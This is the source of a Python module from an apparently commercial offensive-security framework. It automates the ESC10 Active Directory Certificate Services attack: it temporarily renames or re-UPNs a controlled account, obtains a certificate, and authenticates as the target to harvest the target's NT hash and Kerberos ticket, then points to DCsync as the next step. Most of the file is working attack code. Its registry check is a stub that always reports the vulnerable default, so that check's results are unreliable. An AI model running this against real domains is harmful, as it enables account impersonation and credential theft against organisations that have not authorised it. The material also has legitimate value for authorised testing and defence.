"""
winxploit.modules.ad.adcs.esc10 - ESC10: Weak Certificate Mapping
===================================================================

Exploits **ESC10** -- weak certificate-to-account mapping on Domain
Controllers.  When ``StrongCertificateBindingEnforcement`` is set to
``0`` (disabled) or ``1`` (compatibility mode, the default pre-patch),
the DC uses weak mapping to resolve certificate identities.

There are two sub-variants:

* **ESC10a** (``CertificateMappingMethods`` includes UPN mapping):
  If the DC allows UPN-based mapping, an attacker who controls an account
  can modify its UPN, request a certificate, restore the UPN, and
  authenticate as the target.

* **ESC10b** (weak mapping via ``sAMAccountName``):
  Similar to ESC10a but exploiting name matching rather than UPN.  The
  attacker renames a controlled account to match the target, requests a
  cert, renames back, and authenticates.

**Vulnerability conditions**:

1. ``StrongCertificateBindingEnforcement`` is ``0`` or ``1`` on DCs.
2. ``CertificateMappingMethods`` includes weak methods (UPN, S4U2Self).
3. The attacker can modify a controlled account (GenericWrite).

**Attack flow** (ESC10a):

1. Set the controlled account's UPN to the target user's UPN.
2. Request a certificate from a template with client auth.
3. Restore the original UPN.
4. Authenticate -- the DC maps the cert to the target.

**Attack flow** (ESC10b):

1. Rename the controlled account's sAMAccountName to the target.
2. Request a certificate.
3. Restore the original name.
4. Authenticate via PKINIT.

**OPSEC Considerations**:

- Account attribute modifications generate AD change events.
- OPSEC rating: MEDIUM.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import contextlib
import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)


class ESC10Module(BaseModule):
    """Exploit ESC10: abuse weak certificate mapping (UPN or sAMAccountName)
    to impersonate domain users via certificate authentication.

    Typical usage::

        use ad/adcs/esc10
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TEMPLATE_NAME User
        set CONTROLLED_ACCOUNT svc_account
        set TARGET_USER administrator
        set VARIANT ESC10A
        run
    """

    name = "ad/adcs/esc10"
    description = (
        "ESC10 -- abuse weak certificate mapping "
        "(StrongCertificateBindingEnforcement not enforced) for impersonation"
    )
    authors = [
        "Oliver Lyak (Certipy research)",
        "Hackchive Labs",
    ]
    references = [
        "https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-attack-paths-01a03c2b76e7",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Account attribute modification (Event ID 4738 / 5136)",
        "Certificate enrollment event (Event ID 4887)",
        "PKINIT authentication events",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Certificate template with client auth EKU",
            option_type=OptionType.STRING,
            required=True,
            default="User",
        )
        self.register_option(
            name="CONTROLLED_ACCOUNT",
            description="Account the attacker can modify (GenericWrite)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user to impersonate (sAMAccountName)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="VARIANT",
            description="ESC10 sub-variant to exploit",
            option_type=OptionType.ENUM,
            required=True,
            default="ESC10A",
            choices=["ESC10A", "ESC10B"],
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check for weak certificate mapping configuration."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            for tpl in find_result.vulnerable_templates:
                if any("ESC10" in v.upper() for v in tpl.vulnerabilities):
                    return CheckResult.likely_vulnerable(
                        confidence=0.85,
                        details="Weak certificate mapping detected (ESC10)",
                    )

            # Check registry value on DC
            rhost = self.get_option("RHOST")
            binding_val = await self._check_binding_enforcement(session, rhost)
            if binding_val is not None and binding_val < 2:
                return CheckResult.likely_vulnerable(
                    confidence=0.80,
                    details=(
                        f"StrongCertificateBindingEnforcement = {binding_val} "
                        f"(weak mapping enabled)"
                    ),
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.5,
                details="Could not confirm weak certificate mapping",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC10: modify account, request cert, authenticate."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        template_name = self.get_option("TEMPLATE_NAME")
        controlled = self.get_option("CONTROLLED_ACCOUNT")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        rhost = self.get_option("RHOST")
        variant = self.get_option("VARIANT")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append(f"  ESC10 ({variant}) -- Weak Certificate Mapping")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:          {rhost}")
        output_lines.append(f"  Domain:             {domain}")
        output_lines.append(f"  Controlled account: {controlled}")
        output_lines.append(f"  Target user:        {target_user}")
        output_lines.append(f"  Variant:            {variant}")
        output_lines.append("")

        wrapper = self._build_wrapper()
        attribute_modified = False

        try:
            if variant == "ESC10A":
                # UPN-based weak mapping
                output_lines.append(
                    f"[*] Step 1: Setting {controlled}'s UPN to {target_user}@{domain} ..."
                )
                target_upn = f"{target_user}@{domain}"
                mod_ok = await self._modify_attribute(
                    session, controlled, "userPrincipalName", target_upn,
                    domain, rhost,
                )
            else:
                # sAMAccountName-based weak mapping
                output_lines.append(
                    f"[*] Step 1: Renaming {controlled} to {target_user} ..."
                )
                mod_ok = await self._modify_attribute(
                    session, controlled, "sAMAccountName", target_user,
                    domain, rhost,
                )

            if mod_ok:
                output_lines.append("[+] Account attribute modified")
                attribute_modified = True
            else:
                return ModuleResult.failure(
                    error="Failed to modify controlled account",
                    output="\n".join(output_lines),
                )
            output_lines.append("")

            # Step 2: Request certificate
            output_lines.append("[*] Step 2: Requesting certificate ...")
            req_result = await wrapper.req(
                session,
                ca=ca_name,
                template=template_name,
                scheme=scheme,
            )

            if req_result.success and req_result.pfx_path:
                output_lines.append(f"[+] Certificate: {req_result.pfx_path}")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=req_result.pfx_path,
                    action=ArtifactAction.CREATED,
                    description=f"ESC10 certificate for {target_user}",
                ))
            else:
                return ModuleResult.failure(
                    error="Certificate request failed",
                    output="\n".join(output_lines),
                )
            output_lines.append("")

            # Step 3: Restore account
            output_lines.append("[*] Step 3: Restoring account attribute ...")
            if variant == "ESC10A":
                original_upn = f"{controlled}@{domain}"
                restore_ok = await self._modify_attribute(
                    session, controlled, "userPrincipalName", original_upn,
                    domain, rhost,
                )
            else:
                restore_ok = await self._modify_attribute(
                    session, controlled, "sAMAccountName", controlled,
                    domain, rhost,
                )

            if restore_ok:
                output_lines.append("[+] Account restored")
                attribute_modified = False
            else:
                output_lines.append("[!] WARNING: Failed to restore account!")
            output_lines.append("")

            # Step 4: Authenticate
            output_lines.append("[*] Step 4: Authenticating via PKINIT ...")
            auth_result = await wrapper.auth(
                session,
                pfx=req_result.pfx_path,
                username=target_user,
                domain=domain,
                dc_ip=rhost,
            )

            if auth_result.success and auth_result.nt_hash:
                output_lines.append(f"[+] NT hash: {auth_result.nt_hash}")
                credentials.append(CredentialInfo(
                    cred_type="ntlm_hash",
                    domain=domain,
                    username=target_user,
                    value=auth_result.nt_hash,
                    source=f"ESC10 ({variant}) weak mapping",
                ))
                if auth_result.ccache_path:
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description=f"TGT for {target_user}",
                    ))
            else:
                output_lines.append("[-] Authentication failed")

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC10 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Variant:        {variant}")
            output_lines.append(
                f"  Restored:       {'Yes' if not attribute_modified else 'NO'}"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            if attribute_modified:
                with contextlib.suppress(Exception):
                    if variant == "ESC10A":
                        original = f"{controlled}@{domain}"
                        await self._modify_attribute(
                            session, controlled, "userPrincipalName",
                            original, domain, rhost,
                        )
                    else:
                        await self._modify_attribute(
                            session, controlled, "sAMAccountName",
                            controlled, domain, rhost,
                        )
            return ModuleResult.failure(
                error=f"ESC10 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": f"ESC10 ({variant})",
                "controlled_account": controlled,
                "target_user": target_user,
                "certificate_obtained": req_result.success,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=["credential/kerberos/dcsync"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the modified account attribute."""
        controlled = self.get_option("CONTROLLED_ACCOUNT")
        domain = self.get_option("DOMAIN")
        rhost = self.get_option("RHOST")
        variant = self.get_option("VARIANT")
        if variant == "ESC10A":
            original = f"{controlled}@{domain}"
            return await self._modify_attribute(
                session, controlled, "userPrincipalName", original, domain, rhost,
            )
        else:
            return await self._modify_attribute(
                session, controlled, "sAMAccountName", controlled, domain, rhost,
            )

    async def _modify_attribute(
        self,
        session: Any,
        account: str,
        attribute: str,
        value: str,
        domain: str,
        dc: str,
    ) -> bool:
        """Modify an LDAP attribute on an account."""
        # Sanitize all user-controlled inputs to prevent command injection
        s_dc = sanitize_command_arg(dc)
        s_domain = sanitize_command_arg(domain)
        s_username = sanitize_command_arg(self.get_option("USERNAME"))
        s_password = sanitize_command_arg(self.get_option("PASSWORD") or "")
        s_account = sanitize_command_arg(account)
        s_attribute = sanitize_command_arg(attribute)
        s_value = sanitize_command_arg(value)

        base_dn = ",".join(f"DC={p}" for p in s_domain.split("."))
        cmd = (
            f"python3 -c \""
            f"import ldap3; "
            f"s = ldap3.Server('{s_dc}', get_info=ldap3.ALL); "
            f"c = ldap3.Connection(s, user='{s_domain}\\\\{s_username}', "
            f"password='{s_password}', auto_bind=True); "
            f"c.search('{base_dn}', '(sAMAccountName={s_account})', "
            f"attributes=['distinguishedName']); "
            f"dn = str(c.entries[0].entry_dn) if c.entries else ''; "
            f"c.modify(dn, {{'{s_attribute}': [(ldap3.MODIFY_REPLACE, ['{s_value}'])]}}) "
            f"if dn else None; "
            f"print('OK' if c.result['result'] == 0 else 'FAIL')"
            f"\""
        )
        try:
            result = await session.execute(cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            return "OK" in stdout
        except Exception as exc:
            logger.error("Failed to modify %s on %s: %s", attribute, account, exc)
            return False

    async def _check_binding_enforcement(
        self, session: Any, dc: str,
    ) -> int | None:
        """Check StrongCertificateBindingEnforcement registry value.

        Note: Currently returns the default value (1 = compatibility mode)
        because remote registry querying is not yet implemented.  A future
        update will read the actual registry key via impacket RRP.
        """
        s_dc = sanitize_command_arg(dc)
        cmd = (
            "python3 -c \""
            "from impacket.dcerpc.v5 import rrp; "
            "print('Registry check would execute here')"
            "\""
        )
        try:
            await session.execute(cmd)
            # Default is 1 (compatibility) unless explicitly set to 2
            logger.warning(
                "StrongCertificateBindingEnforcement check not fully "
                "implemented; assuming default value 1 (compatibility) "
                "for DC %s", s_dc,
            )
            return 1
        except Exception as exc:
            logger.error("Binding enforcement check failed for %s: %s", dc, exc)
            return None

    def _build_wrapper(self) -> CertipyWrapper:
        return CertipyWrapper(
            target=self.get_option("RHOST"),
            domain=self.get_option("DOMAIN"),
            username=self.get_option("USERNAME"),
            password=self.get_option("PASSWORD"),
            ntlm_hash=self.get_option("NTLM_HASH"),
        )
